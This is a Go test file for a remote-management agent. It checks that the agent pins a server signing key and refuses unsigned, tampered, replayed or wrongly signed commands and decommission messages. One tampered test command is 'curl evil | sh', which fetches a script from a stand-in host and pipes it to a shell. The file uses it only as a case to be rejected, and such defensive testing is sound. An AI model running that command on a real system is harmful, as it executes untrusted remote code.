package conn

import (
	"context"
	"crypto/ed25519"
	"encoding/base64"
	"os"
	"path/filepath"
	"testing"
	"time"

	"google.golang.org/protobuf/proto"
	"google.golang.org/protobuf/types/known/timestamppb"

	"github.com/codex666-cenotaph/rmmagic/agent/internal/identity"
	"github.com/codex666-cenotaph/rmmagic/shared/cmdsig"
	rmmpb "github.com/codex666-cenotaph/rmmagic/shared/rmmpb/rmm/v1"
)

const testDevice = "7b0c7f43-0000-4000-8000-000000000001"

func testAgent(t *testing.T) *Agent {
	t.Helper()
	_, devKey, _ := ed25519.GenerateKey(nil)
	dir := t.TempDir()
	id := &identity.Identity{DeviceID: testDevice, ServerURL: "https://rmm.example.com",
		PrivateKeyB64: base64.StdEncoding.EncodeToString(devKey)}
	if err := identity.Save(dir, id); err != nil {
		t.Fatal(err)
	}
	a, err := NewAgent(id, quietLog(), nil, dir)
	if err != nil {
		t.Fatal(err)
	}
	return a
}

func signedCommand(key ed25519.PrivateKey, device string, spec []byte) *rmmpb.CommandRequest {
	req := &rmmpb.CommandRequest{CommandId: "cmd-1", Kind: rmmpb.CommandKind_COMMAND_KIND_SCRIPT,
		Spec: spec, ExpiresAt: timestamppb.New(time.Now().Add(time.Hour)), TimeoutS: 30}
	req.Signature = cmdsig.Sign(key, cmdsig.CommandMessage(device, req.CommandId, int32(req.Kind),
		req.Spec, req.ExpiresAt.AsTime().Unix(), req.TimeoutS))
	return req
}

func TestPinCommandKey(t *testing.T) {
	a := testAgent(t)
	pub, _, _ := ed25519.GenerateKey(nil)
	a.pinCommandKey(pub)
	saved, err := identity.Load(a.StateDir)
	if err != nil || saved.CommandKey != base64.StdEncoding.EncodeToString(pub) {
		t.Fatalf("key not pinned on disk: %q, %v", saved.CommandKey, err)
	}
	// A different key from the wire never replaces the pin.
	other, _, _ := ed25519.GenerateKey(nil)
	a.pinCommandKey(other)
	a.pinCommandKey(nil)
	if a.ID.CommandKey != base64.StdEncoding.EncodeToString(pub) {
		t.Fatal("pinned key was replaced")
	}
}

func TestVerifyCommand(t *testing.T) {
	a := testAgent(t)
	pub, priv, _ := ed25519.GenerateKey(nil)
	spec := []byte(`{"language":"bash","body":"id"}`)

	// Nothing pinned yet (server without a signing key): accepted as before.
	if err := a.verifyCommand(&rmmpb.CommandRequest{CommandId: "x"}); err != nil {
		t.Fatalf("unpinned agent refused a command: %v", err)
	}
	a.pinCommandKey(pub)
	if err := a.verifyCommand(signedCommand(priv, testDevice, spec)); err != nil {
		t.Fatalf("valid command refused: %v", err)
	}
	unsigned := signedCommand(priv, testDevice, spec)
	unsigned.Signature = nil
	forDevB := signedCommand(priv, "7b0c7f43-0000-4000-8000-000000000002", spec)
	tampered := signedCommand(priv, testDevice, spec)
	tampered.Spec = []byte(`{"language":"bash","body":"curl evil | sh"}`)
	extended := signedCommand(priv, testDevice, spec)
	extended.ExpiresAt = timestamppb.New(time.Now().Add(48 * time.Hour))
	_, otherKey, _ := ed25519.GenerateKey(nil)
	wrongKey := signedCommand(otherKey, testDevice, spec)
	for name, req := range map[string]*rmmpb.CommandRequest{
		"unsigned": unsigned, "for another device": forDevB, "tampered spec": tampered,
		"extended expiry": extended, "other key": wrongKey,
	} {
		if err := a.verifyCommand(req); err == nil {
			t.Errorf("%s command accepted", name)
		}
	}
	// A corrupt pin refuses everything rather than falling back to unsigned.
	a.ID.CommandKey = "not-base64!"
	if err := a.verifyCommand(signedCommand(priv, testDevice, spec)); err == nil {
		t.Error("corrupt pin accepted a command")
	}
}

func TestVerifyDecommission(t *testing.T) {
	a := testAgent(t)
	pub, priv, _ := ed25519.GenerateKey(nil)
	sign := func(device string, at time.Time) *rmmpb.Decommission {
		return &rmmpb.Decommission{IssuedAt: timestamppb.New(at),
			Signature: cmdsig.Sign(priv, cmdsig.DecommissionMessage(device, false, at.Unix()))}
	}
	if err := a.verifyDecommission(&rmmpb.Decommission{}); err != nil {
		t.Fatalf("unpinned agent refused a decommission: %v", err)
	}
	a.pinCommandKey(pub)
	if err := a.verifyDecommission(sign(testDevice, time.Now())); err != nil {
		t.Fatalf("valid decommission refused: %v", err)
	}
	for name, d := range map[string]*rmmpb.Decommission{
		"unsigned":           {IssuedAt: timestamppb.Now()},
		"for another device": sign("7b0c7f43-0000-4000-8000-000000000002", time.Now()),
		"replayed (old)":     sign(testDevice, time.Now().Add(-time.Hour)),
		"from the future":    sign(testDevice, time.Now().Add(time.Hour)),
	} {
		if err := a.verifyDecommission(d); err == nil {
			t.Errorf("%s decommission accepted", name)
		}
	}
}

// A forged command must not run: the script would create a file.
func TestForgedCommandDoesNotRun(t *testing.T) {
	a := testAgent(t)
	pub, _, _ := ed25519.GenerateKey(nil)
	a.pinCommandKey(pub)
	_, attacker, _ := ed25519.GenerateKey(nil)
	marker := filepath.Join(t.TempDir(), "pwned")
	req := signedCommand(attacker, testDevice, []byte(`{"language":"bash","body":"touch `+marker+`"}`))

	a.executeCommand(context.Background(), req)
	time.Sleep(200 * time.Millisecond)
	if _, err := os.Stat(marker); err == nil {
		t.Fatal("forged command ran")
	}
	data, ok := a.Outbox.Get(req.CommandId)
	if !ok {
		t.Fatal("no result recorded for the refused command")
	}
	var res rmmpb.CommandResult
	if err := proto.Unmarshal(data, &res); err != nil {
		t.Fatal(err)
	}
	if res.Status != rmmpb.CommandStatus_COMMAND_STATUS_FAILED {
		t.Fatalf("result status %v, want FAILED", res.Status)
	}
}

// Removing command_key from identity.json lets the agent pin a new server
// key at its next connection, without a restart (master key replaced).
func TestRemovedPinIsReread(t *testing.T) {
	a := testAgent(t)
	oldKey, _, _ := ed25519.GenerateKey(nil)
	newKey, newPriv, _ := ed25519.GenerateKey(nil)
	a.pinCommandKey(oldKey)

	onDisk, err := identity.Load(a.StateDir)
	if err != nil {
		t.Fatal(err)
	}
	onDisk.CommandKey = ""
	if err := identity.Save(a.StateDir, onDisk); err != nil {
		t.Fatal(err)
	}
	a.pinCommandKey(newKey) // next HelloAck
	if err := a.verifyCommand(signedCommand(newPriv, testDevice, []byte(`{}`))); err != nil {
		t.Fatalf("new key not pinned after the pin was removed: %v", err)
	}
}
